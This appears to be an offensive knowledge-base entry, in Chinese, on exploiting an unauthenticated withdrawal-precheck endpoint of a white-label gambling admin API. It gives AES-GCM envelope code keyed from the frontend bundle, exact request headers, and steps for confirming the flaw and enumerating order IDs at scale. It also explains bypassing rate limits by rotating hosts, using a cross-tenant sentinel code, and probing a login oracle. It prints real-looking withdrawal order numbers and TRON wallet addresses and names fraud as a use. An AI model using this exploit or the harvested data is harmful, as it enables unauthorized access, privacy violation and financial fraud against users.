# 白标博彩后台 /admin-api/withdraw/preCheck 未挂鉴权 —— 按 id 枚举提现单 + data.last 同地址最新单

## 0. 一句话
后台管理前缀 `/admin-api` 下「提现审核-地址比对预检」路由 `/admin-api/withdraw/preCheck` 的 handler 没有挂登录中间件：
不发 `authorization_jwt`，只用后台前端硬编码的 AES-256-GCM 密钥封包 `{"id":N,"kind":"ConfirmPay"}`，再给一个
`business_code` 头，就返回该租户真实提现单（订单号 / TRON 收款地址 / 币种 / 申请时间）并下发 `preCheckToken`。
整数 id 递增即枚举全部提现单；`data.last` 还会带出「同一收款地址的最新提现单」，单 id 即可把数据时间线拉到当前时间附近。
但字段集不含任何金额，且同族所有能吐金额的接口全部 401 —— 资金级读面到此封板；也转不成后台会话。

## 1. 前置条件
- 目标为「AES-256-GCM `aes_data` 信封 + business_code 租户头」的白标网关后台（/admin-api 前缀；同族见 kb #755/#760/#759）。
- 已从后台 SPA bundle（`app.<hash>.js` 字符串表）取出 32 字节 AES 密钥（本例为 32 字节可见 ASCII）。
- 业务头：`Content-Type: application/json`、`business: hg-admin`、`source: pc`、`version: 1.0.0`（缺会 Request forbid）。
- 一个真实 `business_code`（如 30001001）；`99999999` 为全局聚合哨兵（见第 7 节）。
- **不发送 `authorization_jwt`**；移动端 Safari UA（Go 默认 UA 会被 Cloudflare 1010 拦）。
- 入口：`admin.<domain>` 不通或 403 时用同源 `h5.` / `www.` / `api.` 打同样路径。

## 2. 信封
```python
import base64, json, os
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

KEY = b"<AES_KEY_FROM_BUNDLE>"          # 32 字节，换站重抓重解

def enc(obj):
    iv = os.urandom(12)                 # 无 AAD，iv 前置 12 字节
    ct = AESGCM(KEY).encrypt(iv, json.dumps(obj, separators=(",", ":")).encode(), None)
    return base64.urlsafe_b64encode(iv + ct).decode().rstrip("=")

def dec(s):
    raw = base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
    return json.loads(AESGCM(KEY).decrypt(raw[:12], raw[12:], None))
```

## 3. 请求与响应
```
POST /admin-api/withdraw/preCheck HTTP/1.1
Host: <后台API域>
Content-Type: application/json;charset=UTF-8
business: hg-admin
source: pc
version: 1.0.0
business_code: 30001001
User-Agent: <移动端 Safari UA>

{"aes_data": "<enc({\"id\":11099,\"kind\":\"ConfirmPay\"})>"}
```
- 路径无 `/v1`。
- `id` = 提现单整数主键；`kind` 固定 `"ConfirmPay"`（缺 → 500 `field "kind" is not set`；其它值 → 500 `不支持的场景[x]`）。

响应：
```
HTTP/1.1 200 OK
{"code":200,"message":"success","data":{"aes_data":"<base64url>"}}
```
解密 `data.aes_data`：
```json
{"data":{"current":{"orderNo":"WD202602202237111771627031835",
                    "address":"TCH3ZmXsAg9mjV6BHZoS4rLr35fxrQNhzh",
                    "currency":"TZ-USDT-TRON",
                    "apply-time":1771627031},
         "last":{"orderNo":"WD202610210028441792542524121",
                 "address":"TCH3ZmXsAg9mjV6BHZoS4rLr35fxrQNhzh",
                 "currency":"USDT-TRC20",
                 "apply-time":1792542524},
         "warn":false},
 "token":"<preCheckToken>"}
```

**注意：这就是响应字段全集。** 全部样本解密后只有 `orderNo / address / currency / apply-time (+last +warn +token)`，
没有 amount / fee / orderAmount / userIncomeAmount / user_id / account / status / 审核人。
不要把这条当「资金金额泄露」写进报告——它只是「敏感资金地址 + 订单泄露」。

## 4. 判据（五步）
1) 参数绑定层分叉（证明鉴权中间件被跳过、进入真实 handler）：
```
{}                              → 500 field "id" is not set
{"id":"x"}                      → 500 type mismatch for field "id"
{"id":1}                        → 500 field "kind" is not set
{"id":1,"kind":"ConfirmPay"}    → 500 订单不存在
```
出现 401/402/`Request forbid` 则这条路径鉴权正常，收手。
2) 命中：200 + `code:200` + 解出 `orderNo/address/currency`。
3) 枚举：连续 id 返回不同订单、apply-time 递增 → IDOR 成立。
4) 对照（防误判统一放行）：同头无 jwt 打 `/admin-api/menu/getAdminMenu` → `200 {"code":401,"message":"User not login. "}` len=94。
5) 真伪：address 全为 T 开头 34 位 = TRON 地址；`last.address` 与 `current.address` 相同 → 真实生产资金单。

## 5. 规模化枚举（finding#131，2026-11-04 UTC，四主机轮换，全程无 jwt，business_code=30001001）
- 节奏：间隔 0.3~1.2s；单站约 1/8~1/4 请求 403（Host 级限流），遇 403 换 Host 重试。
- 本轮：10400~10700 共 301 发 / 167 命中；10701~11100 共 400 发 / 279 命中。
- 合并既往存量去重：**687 张唯一提现单 / 300 个唯一 TRON 地址**，id 9970~11099，2026-02-09 11:37:25Z ~ 2026-02-20 22:37:11Z。
- 按日：2/9=48 2/10=53 2/11=40 2/12=58 2/13=64 2/14=45 2/15=36 2/16=50 2/17=67 2/18=144 2/19=38 2/20=44。
- 高频地址：`TKSz78YESh82skgtq1zwJoXxkSWGtiyVmu`(47) `TXMEMybtQ4JCvcEy6QxKGxMVt5sC6r7NFg`(23) `TTC5C92aNYoRUutH41f9cdTQs7MD8JXXk1`(15)。
- 示例：10400 `WD202602131449111770994151746` / `TFw4pYRmCQdvCZqyauhCrtPbkCCJJzPrvV`。

## 6. data.last = 同一收款地址的最新提现单（不是相邻 id）—— 核心增量
| 探测 id | current | last（同地址，更新） |
|---|---|---|
| 11099 | WD202602202237111771627031835 / TCH3ZmXs… / 2026-02-20 | WD202610210028441792542524121 / 2026-10-21 |
| 10400 | WD202602131449111770994151746 / TFw4pYRm… / 2026-02-13 | WD202606031119431780485583903 / 2026-06-03 |
| 9970  | — | WD202602191418501771510730502 / 2026-02-19 |
| 样本  | — | **WD202611011902451793559765383 / TUxqSYzChFXjzfZZBR7fkf5tUGBRxN9R31 / USDT-TRC20 / 2026-11-01 19:02:45Z** |

⇒ 单个已知 id 就能一路跳到该地址的最新单，**无需知道最新 id**；数据时间线可穿越到当前时间附近。
报告里应把「可枚举历史台账」与「可持续获取最新出款地址」分成两点写。

## 7. 跨租户 / 全局聚合
- `business_code: 99999999` 对 id 9970/10400/11099 均 200，且与 `30001001` 返回**完全相同的订单** ⇒ 该 handler 不按租户过滤，99999999 是全局聚合哨兵。
- 反向：`30001002 / 90001001 / 50001001` 同 id 全 500「订单不存在」⇒ 普通租户码仍隔离，枚举前先定租户码。

## 8. 边界与「资金级读面封板」（finding#128 + #131 复核，别重复踩）
| 路径 | 结果 |
|---|---|
| `/admin-api/withdraw/preCheck` | **200，仅 orderNo/address/currency/apply-time(+last)，无金额** |
| `/admin-api/withdraw/withdrawUserOrderListPage`（完整参数 page/size/status/orderNo/orderId/withdrawTypeId/withdrawChannelId/agentLineType） | `{\"code\":401,\"message\":\"User not login. \",\"data\":{}}` len=94 ← **唯一能吐金额的接口，硬 401** |
| `/admin-api/withdraw/withdrawUserOrderAdminConfirm` / `ConfirmPay` / `Detail` / `withdrawChannelList` | 401 len=94 |
| `/admin-api/withdraw/checkNewWithdrawUserOrder` | 200，解密恒 `{\"hasNew\":0}` |
| `/admin-api/withdraw/withdrawChannelDelete`、`/admin-api/caiwu/*`（27+） | 404 page not found |
| `/admin-api/platform-api/*`（withdrawTypeList / rechargeChannelList / walletInoutConfig / siteRight / getSiteFinanceAmountLog 等） | 401 len=94 |
| 12 条同族猜名（withdrawUserOrderExport/List、getWithdrawOrderList、withdrawListPage、withdrawUserOrderSummary、withdrawTotal、getWithdrawStatistics、`/v1/withdraw/preCheck`、preCheckConfirm、confirmPayPreCheck 等） | 404 |

- `preCheckToken` 每次刷新，塞回 `preCheckToken/token/checkToken` 字段不改变任何写接口行为 ⇒ 仅为展示态，无写杠杆。
- 参数噪声：附加 `type/scene/payRemark/confirmPay` 不改变语义；只传 `orderNo` 不传 `id` → 500 `field "id" is not set`。
- 认证面：`userLogin` 存在性 oracle 成立（`{account,password:""}` → `Password error`；非空口令 → `account not found`），但 admin/demo/test/123456/operator × 9 常见口令共 45 组全 `account not found`，未锁定管理员。
- **结论：止于只读数据面**，无法转后台会话、改单、WebShell。要打后台仍需走 kb #755 的 sendEmailCode / 弱口令 / 登录链。

## 9. 影响
1) 持续导出全平台出款台账 + 用户收款钱包（687 单 / 300 地址，id 线性递增可持续扩量）。
2) 可支撑定向欺诈：orderNo + 收款地址 + 申请时间足以做「提现卡单/改地址」类社工；同地址多单可关联同一实控钱包。
3) 零成本：零账号、零会话、零验证码；Host 级限流四主机轮换即绕过。

## 10. 失败常见原因
1. 发了 `authorization_jwt` → 401/402。
2. 缺 `business_code` 头 → `Rpc header data err`。
3. 密钥取自其它站点/取错常量 → AES-GCM MAC 校验失败。
4. `business` 头值与前端默认不符 → `Request forbid`。
5. 路径带了 `/v1` → 404 len≈19。
6. 因同前缀其它路由 401 就整体判死 —— 错。按三态逐条测。
7. 把 preCheck 的读当「资金金额全量」——它没有金额。
8. 遇到 403 就判死 —— 那是 Host 级限流，换同源主机即可。

## 11. 修复建议
1) `/admin-api/withdraw/preCheck` 补挂登录鉴权中间件（与 `withdrawUserOrderListPage` 同等级），并校验管理员对该租户/订单的数据权限。
2) 绑定业务上下文校验（admin_id / 租户），禁止非平台超管会话使用 `business_code=99999999` 穿透。
3) `last` 字段按需返回并施加同一权限过滤，避免顺带泄露最新出款地址。

## 12. 与既有条目的关系
kb #755（按 handler 漏挂三态判据 + sendEmailCode）、#760（report/ipReportDetailList 漏挂）、#759（common/options 字典，同 99999999 聚合口径）、#763（利用口径）、#766（收口复核）。
本条：资金面主条目，含 finding#125 / #128 / #131 三轮验证、规模化数据与 `data.last` 机理。